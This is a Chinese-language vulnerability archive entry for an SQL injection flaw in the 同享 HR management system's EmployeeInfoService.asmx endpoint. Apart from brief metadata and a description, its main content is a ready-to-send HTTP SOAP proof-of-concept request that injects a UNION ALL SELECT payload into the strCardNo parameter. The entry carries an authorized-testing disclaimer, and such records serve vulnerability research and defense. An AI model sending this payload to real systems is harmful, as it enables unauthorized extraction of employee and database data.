---
title: 同享人力资源管理系统 /Service/EmployeeInfoService.asmx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 同享人力资源管理系统
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#Tongxiang
biupoc_url: https://poc.biu.life/ti/qFFa5JBGglhKwkfgwN8h7eoKVgpFMNZUEJiCtJWlTVuo0CwtO69Fekgw2LxAl9QCFgTqpW6VkyKkf5Olv9qGN21uT029ha1LJXTXoUslSCEPr6kQa6e2GvW7bByfC4kLhi1bJKHSbYg
references:
- https://blog.csdn.net/weixin_45790890/article/details/141137476
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E5%90%8C%E4%BA%AB%E4%BA%BA%E5%8A%9B%E7%AE%A1%E7%90%86%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0/%E5%90%8C%E4%BA%AB%E4%BA%BA%E5%8A%9B%E7%AE%A1%E7%90%86%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0SFZService.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xc_214/article/details/144272830
- https://avd.aliyun.com/detail?id=AVD-2021-890250
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 同享人力资源管理系统 /Service/EmployeeInfoService.asmx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qFFa5JBGglhKwkfgwN8h7eoKVgpFMNZUEJiCtJWlTVuo0CwtO69Fekgw2LxAl9QCFgTqpW6VkyKkf5Olv9qGN21uT029ha1LJXTXoUslSCEPr6kQa6e2GvW7bByfC4kLhi1bJKHSbYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：同享人力资源管理系统
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

同享人力资源管理系统存在SQL注入漏洞，该漏洞位于接口/Service/EmployeeInfoService.asmx的GetEmployeeByCardNo方法中。攻击者可以通过构造恶意的SQL语句注入到strCardNo参数中，获取数据库中的敏感信息，如数据库版本、用户信息等。

## PoC

```http
POST /Service/EmployeeInfoService.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 535
Content-Type: text/xml; charset=utf-8
Cookie: 
Soapaction: "http://tempuri.org/GetEmployeeByCardNo"
Accept-Encoding: gzip

<?xml version="1.0" encoding="utf-8"?> <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetEmployeeByCardNo xmlns="http://tempuri.org/">
      <strCardNo>1' UNION ALL SELECT NULL,sys.fn_sqlvarbasetostr(HashBytes('MD5','htqqjruf')),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--</strCardNo>
    </GetEmployeeByCardNo>
  </soap:Body>
</soap:Envelope> </soap:Envelope>
```

独立文件：[`pocs/2025/2025_同享人力资源管理系统-service-employeeinfoservice-asmx-sql-注入漏洞.http`](../../pocs/2025/2025_同享人力资源管理系统-service-employeeinfoservice-asmx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Tongxiang
- https://blog.csdn.net/weixin_45790890/article/details/141137476
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E5%90%8C%E4%BA%AB%E4%BA%BA%E5%8A%9B%E7%AE%A1%E7%90%86%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0/%E5%90%8C%E4%BA%AB%E4%BA%BA%E5%8A%9B%E7%AE%A1%E7%90%86%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0SFZService.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/xc_214/article/details/144272830
- https://avd.aliyun.com/detail?id=AVD-2021-890250
- https://zhuanlan.zhihu.com/p/1932214870562047555
